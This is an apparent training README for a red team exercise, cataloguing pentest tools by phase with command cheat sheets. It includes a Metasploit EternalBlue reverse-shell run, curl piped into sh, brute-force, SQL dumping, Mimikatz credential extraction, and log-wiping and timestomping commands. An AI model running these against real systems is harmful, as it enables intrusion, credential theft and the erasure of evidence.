# MICAC - Ethical Hacking / Red Team tools Repository

> **Purpose**: Comprehensive resource for red teaming and penetration testing activities for the final attack-defense exercise.

## Table of Contents

- [Penetration Testing Phases](#penetration-testing-phases)
  - [1. Reconnaissance](#1-reconnaissance)
  - [2. Scanning & Enumeration](#2-scanning--enumeration)
  - [3. Gaining Access](#3-gaining-access)
  - [4. Maintaining Access](#4-maintaining-access)
  - [5. Covering Tracks](#5-covering-tracks)
  - [6. Reporting](#6-reporting)
- [Tools by Category](#tools-by-category)


---

## Penetration Testing Phases

### 1. Reconnaissance/Footprinting

**Objective**: Gather information about the target without direct interaction

#### Passive Reconnaissance Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **theHarvester** | Email, subdomain, host enumeration from public sources | `sudo apt install theharvester`<br>GitHub: https://github.com/laramies/theHarvester | `theharvester -d example.com -b google,bing,linkedin` |
| **Maltego** | Visual OSINT and link analysis | https://www.maltego.com/downloads/ | GUI-based, requires registration |
| **Recon-ng** | Modular reconnaissance framework | `sudo apt install recon-ng`<br>GitHub: https://github.com/lanmaster53/recon-ng | `recon-ng`<br>`marketplace install all`<br>`modules load recon/domains-hosts/...` |
| **Shodan** | Internet-connected device search engine | https://www.shodan.io/<br>`pip install shodan` | `shodan search apache`<br>`shodan host <IP>` |
| **SpiderFoot** | OSINT automation tool | GitHub: https://github.com/smicallef/spiderfoot | `python3 sf.py -l 127.0.0.1:5001` |
| **Google Dorks** | Advanced Google search techniques | N/A (search technique) | `site:example.com filetype:pdf`<br>`inurl:admin` |
| **Sublist3r** | Subdomain enumeration | GitHub: https://github.com/aboul3la/Sublist3r | `sublist3r -d example.com` |
| **Amass** | Network mapping and asset discovery | GitHub: https://github.com/OWASP/Amass | `amass enum -d example.com` |

**Quick Reference**:
```bash
# theHarvester - Gather emails, subdomains, IPs
theharvester -d target.com -b google,bing,linkedin -l 500

# Recon-ng - Modular reconnaissance
recon-ng
marketplace search
marketplace install recon/domains-hosts/brute_hosts
modules load recon/domains-hosts/brute_hosts
options set SOURCE example.com
run

# Shodan - Search for exposed services
shodan search "apache country:US"
shodan host 192.168.1.1

# Sublist3r - Subdomain enumeration
sublist3r -d example.com -o output.txt
```

#### Active Reconnaissance Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Nmap** | Network scanning and service discovery | `sudo apt install nmap`<br>https://nmap.org | `nmap -sV -sC -p- <target>` |
| **Masscan** | Fast port scanner | `sudo apt install masscan`<br>GitHub: https://github.com/robertdavidgraham/masscan | `masscan -p1-65535 <target> --rate=1000` |
| **DNSRecon** | DNS enumeration | `sudo apt install dnsrecon` | `dnsrecon -d example.com -t axfr` |
| **Fierce** | DNS reconnaissance | `pip install fierce` | `fierce --domain example.com` |

**Quick Reference**:
```bash
# Nmap - Comprehensive network scan
nmap -sV -sC -O -p- -oA output_scan 192.168.1.0/24
nmap -sU -p 53,161,162 192.168.1.1  # UDP scan
nmap --script vuln 192.168.1.1       # Vulnerability scanning

# Masscan - Fast port discovery
masscan -p1-65535,U:1-65535 192.168.1.0/24 --rate=10000

# DNSRecon - DNS enumeration
dnsrecon -d example.com -t axfr       # Zone transfer
dnsrecon -d example.com -t brt -D /usr/share/wordlists/dnsmap.txt
```

---

### 2. Scanning & Enumeration / Fingerprinting

**Objective**: Identify live hosts, open ports, services, and vulnerabilities

#### Network Scanning Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Nmap** | Network mapper and port scanner | Built-in Kali<br>https://nmap.org | `nmap -sV -sC <target>` |
| **Netdiscover** | Active/passive network scanner | `sudo apt install netdiscover` | `netdiscover -r 192.168.1.0/24` |
| **Angry IP Scanner** | Fast network scanner | https://angryip.org/ | GUI-based |

#### Service Enumeration Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Enum4linux** | SMB/Samba enumeration | `sudo apt install enum4linux` | `enum4linux -a <target>` |
| **SMBMap** | SMB share enumeration | `pip install smbmap` | `smbmap -H <target>` |
| **NBTScan** | NetBIOS scanner | `sudo apt install nbtscan` | `nbtscan 192.168.1.0/24` |
| **SNMP-Check** | SNMP enumeration | `sudo apt install snmp` | `snmp-check <target>` |
| **LDAPSearch** | LDAP enumeration | Built-in most Linux | `ldapsearch -x -h <target>` |

#### Vulnerability Scanning Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Nessus** | Comprehensive vulnerability scanner | https://www.tenable.com/products/nessus | Web GUI (Commercial/Free) |
| **OpenVAS** | Open-source vulnerability scanner | `sudo apt install openvas` | `gvm-setup`, access via web GUI |
| **Nikto** | Web server scanner | `sudo apt install nikto` | `nikto -h http://target.com` |
| **Nuclei** | Fast vulnerability scanner | GitHub: https://github.com/projectdiscovery/nuclei | `nuclei -u https://target.com` |

**Quick Reference**:
```bash
# Service Enumeration
enum4linux -a 192.168.1.10
smbmap -H 192.168.1.10 -u guest -p ""
smbclient -L //192.168.1.10 -N

# SNMP Enumeration
snmp-check 192.168.1.10
onesixtyone -c community.txt 192.168.1.10

# Web Enumeration
nikto -h http://192.168.1.10
whatweb http://192.168.1.10

# Nuclei scanning
nuclei -u https://target.com -t cves/
```

---

### 3. Gaining Access / Exploitation

**Objective**: Exploit vulnerabilities to gain unauthorized access

#### Exploitation Frameworks

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Metasploit Framework** | Comprehensive exploitation framework | Built-in Kali<br>GitHub: https://github.com/rapid7/metasploit-framework | `msfconsole`<br>`search <vuln>`<br>`use exploit/...` |
| **SearchSploit** | Offline exploit database | Built-in Kali<br>`sudo apt install exploitdb` | `searchsploit apache 2.4` |

#### Password Attack Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Hydra** | Network login cracker | `sudo apt install hydra`<br>GitHub: https://github.com/vanhauser-thc/thc-hydra | `hydra -L users.txt -P pass.txt ssh://192.168.1.10` |
| **John the Ripper** | Password hash cracker | Built-in Kali<br>https://www.openwall.com/john/ | `john --wordlist=rockyou.txt hashes.txt` |
| **Hashcat** | Advanced password recovery | `sudo apt install hashcat`<br>https://hashcat.net/hashcat/ | `hashcat -m 1000 -a 0 hashes.txt rockyou.txt` |
| **Medusa** | Parallel password cracker | `sudo apt install medusa` | `medusa -h 192.168.1.10 -u admin -P pass.txt -M ssh` |
| **CeWL** | Custom wordlist generator | `sudo apt install cewl` | `cewl -d 2 -m 5 -w wordlist.txt http://target.com` |
| **Patator** | Multi-protocol brute forcer | GitHub: https://github.com/lanjelot/patator | `patator ssh_login host=192.168.1.10 user=FILE0 password=FILE1` |

#### Web Application Attack Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Burp Suite** | Web application testing platform | https://portswigger.net/burp<br>Built-in Kali | Launch GUI, configure proxy |
| **OWASP ZAP** | Web application security scanner | `sudo apt install zaproxy`<br>https://www.zaproxy.org/ | `zaproxy` (GUI) |
| **SQLMap** | Automated SQL injection tool | `sudo apt install sqlmap`<br>GitHub: https://github.com/sqlmapproject/sqlmap | `sqlmap -u "http://target.com?id=1" --dbs` |
| **WPScan** | WordPress vulnerability scanner | `sudo apt install wpscan`<br>GitHub: https://github.com/wpscanteam/wpscan | `wpscan --url http://target.com` |
| **Gobuster** | Directory/file brute forcer | `sudo apt install gobuster` | `gobuster dir -u http://target.com -w wordlist.txt` |
| **Dirb** | Web content scanner | `sudo apt install dirb` | `dirb http://target.com` |
| **Dirsearch** | Web path scanner | GitHub: https://github.com/maurosoria/dirsearch | `dirsearch -u http://target.com` |
| **Ffuf** | Fast web fuzzer | `sudo apt install ffuf` | `ffuf -u http://target.com/FUZZ -w wordlist.txt` |

#### Network Attack Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Responder** | LLMNR/NBT-NS poisoner | `sudo apt install responder`<br>GitHub: https://github.com/lgandx/Responder | `responder -I eth0 -wrf` |
| **Wireshark** | Network protocol analyzer | `sudo apt install wireshark` | `wireshark` (GUI) |
| **Aircrack-ng** | WiFi security testing suite | `sudo apt install aircrack-ng` | `aircrack-ng -w wordlist.txt capture.cap` |
| **Bettercap** | Network attack framework | https://www.bettercap.org/ | `bettercap -iface eth0` |

**Quick Reference**:
```bash
# Metasploit
msfconsole
search ms17-010
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS 192.168.1.10
set PAYLOAD windows/x64/meterpreter/reverse_tcp
set LHOST 192.168.1.5
exploit

# Password Cracking
# Hydra - SSH brute force
hydra -l admin -P /usr/share/wordlists/rockyou.txt ssh://192.168.1.10

# John the Ripper
john --wordlist=/usr/share/wordlists/rockyou.txt hashes.txt
john --show hashes.txt

# Hashcat - MD5 crack
hashcat -m 0 -a 0 hashes.txt /usr/share/wordlists/rockyou.txt

# Web Application Testing
# SQLMap
sqlmap -u "http://target.com/page.php?id=1" --dbs
sqlmap -u "http://target.com/page.php?id=1" -D dbname --tables
sqlmap -u "http://target.com/page.php?id=1" -D dbname -T users --dump

# Gobuster directory enumeration
gobuster dir -u http://target.com -w /usr/share/wordlists/dirb/common.txt -x php,txt,html

# WPScan
wpscan --url http://target.com --enumerate u,p,t --api-token YOUR_TOKEN
```

---

### 4. Maintaining Access / Post-exploitation

**Objective**: Establish persistence and maintain control over compromised systems

#### Persistence Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Metasploit Persistence** | Various persistence modules | Built-in Metasploit | `run persistence -h` |
| **PowerSploit** | PowerShell post-exploitation | GitHub: https://github.com/PowerShellMafia/PowerSploit | Import module, use cmdlets |
| **Empire/Starkiller** | Post-exploitation framework | GitHub: https://github.com/BC-SECURITY/Empire | Server + GUI client |

#### Privilege Escalation Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **LinPEAS** | Linux privilege escalation script | GitHub: https://github.com/carlospolop/PEASS-ng | `./linpeas.sh` |
| **WinPEAS** | Windows privilege escalation script | GitHub: https://github.com/carlospolop/PEASS-ng | `.\winpeas.exe` |
| **LinEnum** | Linux enumeration script | GitHub: https://github.com/rebootuser/LinEnum | `./LinEnum.sh` |
| **Linux Exploit Suggester** | Kernel exploit suggester | GitHub: https://github.com/mzet-/linux-exploit-suggester | `./linux-exploit-suggester.sh` |
| **Windows Exploit Suggester** | Windows vulnerability identifier | GitHub: https://github.com/AonCyberLabs/Windows-Exploit-Suggester | `python windows-exploit-suggester.py --update` |
| **BeRoot** | Privilege escalation checker | GitHub: https://github.com/AlessandroZ/BeRoot | Platform-specific execution |
| **GTFOBins** | Unix binary exploitation database | https://gtfobins.github.io/ | Reference website |

#### Command & Control (C2) Frameworks

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **Cobalt Strike** | Commercial adversary simulation | https://www.cobaltstrike.com/ (Commercial) | Team server + client |
| **Sliver** | Open-source C2 framework | GitHub: https://github.com/BishopFox/sliver | `./sliver-server` |
| **Empire** | PowerShell & Python C2 | GitHub: https://github.com/BC-SECURITY/Empire | `./empire --rest` |
| **Covenant** | .NET C2 framework | GitHub: https://github.com/cobbr/Covenant | `dotnet run` |
| **Merlin** | Go-based HTTP/2 C2 | GitHub: https://github.com/Ne0nd0g/merlin | `./merlinServer-Linux-x64` |
| **Mythic** | Collaborative C2 platform | GitHub: https://github.com/its-a-feature/Mythic | `sudo ./install_docker_ubuntu.sh` |
| **PoshC2** | PowerShell C2 | GitHub: https://github.com/nettitude/PoshC2 | `posh-server` |

#### Lateral Movement Tools

| Tool | Purpose | Installation/Source | Basic Usage |
|------|---------|-------------------|-------------|
| **CrackMapExec** | Swiss army knife for pentesting networks | `sudo apt install crackmapexec` | `crackmapexec smb 192.168.1.0/24` |
| **Impacket** | Network protocols toolkit | `pip install impacket`<br>GitHub: https://github.com/SecureAuthCorp/impacket | Various scripts (psexec, wmiexec, etc.) |
| **BloodHound** | Active Directory attack path analysis | GitHub: https://github.com/BloodHoundAD/BloodHound | `neo4j start`, run BloodHound GUI |
| **Mimikatz** | Windows credential extraction | GitHub: https://github.com/gentilkiwi/mimikatz | `privilege::debug`<br>`sekurlsa::logonpasswords` |
| **Evil-WinRM** | Windows Remote Management shell | `sudo gem install evil-winrm` | `evil-winrm -i 192.168.1.10 -u admin -p pass` |

**Quick Reference**:
```bash
# Linux Privilege Escalation
# LinPEAS
curl -L https://github.com/carlospolop/PEASS-ng/releases/latest/download/linpeas.sh | sh
./linpeas.sh -a  # All checks

# Check for SUID binaries
find / -perm -4000 -type f 2>/dev/null

# Check sudo permissions
sudo -l

# Windows Privilege Escalation
# WinPEAS
.\winPEASx64.exe

# Mimikatz
privilege::debug
sekurlsa::logonpasswords
lsadump::sam

# Lateral Movement with Impacket
# PSExec
psexec.py domain/user:password@192.168.1.10

# WMI Exec
wmiexec.py domain/user:password@192.168.1.10

# CrackMapExec
crackmapexec smb 192.168.1.0/24 -u admin -p password --shares
crackmapexec smb 192.168.1.10 -u admin -H <NTLM_HASH> -x "whoami"

# BloodHound Data Collection
# On Windows (SharpHound)
.\SharpHound.exe -c All
# On Linux
bloodhound-python -u user -p password -d domain.com -dc dc.domain.com -c All
```

---

### 5. Covering Tracks

**Objective**: Remove evidence of compromise and maintain stealth

#### Anti-Forensics Tools

| Tool | Purpose | Basic Commands |
|------|---------|----------------|
| **Log Clearing (Linux)** | Remove command history | `history -c`<br>`cat /dev/null > ~/.bash_history`<br>`rm ~/.bash_history` |
| **Log Clearing (Windows)** | Clear event logs | `wevtutil cl System`<br>`wevtutil cl Security`<br>`wevtutil cl Application` |
| **Timestomp** | Modify file timestamps | Part of Metasploit Meterpreter |
| **Secure Delete** | Permanently delete files | `shred -vfz -n 10 file.txt`<br>`wipe -rfi file.txt` |

**Quick Reference**:
```bash
# Linux - Clear tracks
unset HISTFILE
export HISTSIZE=0
echo "" > ~/.bash_history
rm -rf /var/log/auth.log  # (if root)

# Modify file timestamps
touch -r /bin/ls malicious_file  # Match timestamp to legitimate file

# Windows - Clear event logs (requires admin)
wevtutil cl System
wevtutil cl Security
wevtutil cl Application

# Metasploit Meterpreter
clearev  # Clear event logs
timestomp file.exe -f C:\Windows\System32\calc.exe  # Match timestamps
```

---

### 6. Reporting

**Objective**: Document findings, impact, and recommendations

#### Report Sections
1. **Executive Summary**: High-level overview for management
2. **Technical Details**: Detailed vulnerability information
3. **Risk Assessment**: Impact and likelihood ratings (CVSS scores)
4. **Remediation**: Prioritized recommendations
5. **Appendices**: Evidence, logs, and screenshots

#### Reporting Tools

| Tool | Purpose | Installation/Source |
|------|---------|-------------------|
| **Dradis** | Collaboration and reporting | https://dradisframework.com/ |
| **Faraday** | Collaborative penetration test IDE | GitHub: https://github.com/infobyte/faraday |
| **Serpico** | Penetration testing report generation | GitHub: https://github.com/SerpicoProject/Serpico |
| **PlexTrac** | Security testing platform | https://plextrac.com/ (Commercial) |

---

## Tools by Category


### Password Lists

| Resource | Description | Location |
|----------|-------------|----------|
| **RockYou** | Most popular password list | `/usr/share/wordlists/rockyou.txt` (Kali) |
| **SecLists** | Comprehensive collection | GitHub: https://github.com/danielmiessler/SecLists |
| **CrackStation** | Large wordlists | https://crackstation.net/crackstation-wordlist-password-cracking-dictionary.htm |

### Payload Generators

| Tool | Purpose | Installation/Source |
|------|---------|-------------------|
| **MSFVenom** | Metasploit payload generator | Built-in Metasploit |
| **PayloadsAllTheThings** | Payload repository | GitHub: https://github.com/swisskyrepo/PayloadsAllTheThings |
| **Donut** | Shellcode generator | GitHub: https://github.com/TheWover/donut |

### Useful Scripts & Resources

| Resource | Description | URL |
|----------|-------------|-----|
| **HackTricks** | Pentesting knowledge base | https://book.hacktricks.xyz/ |
| **GTFOBins** | Unix binaries exploitation | https://gtfobins.github.io/ |
| **LOLBAS** | Living Off The Land Binaries (Windows) | https://lolbas-project.github.io/ |
| **WADComs** | Windows/AD enumeration commands | https://wadcoms.github.io/ |
| **Reverse Shell Generator** | Reverse shell cheat sheet | https://www.revshells.com/ |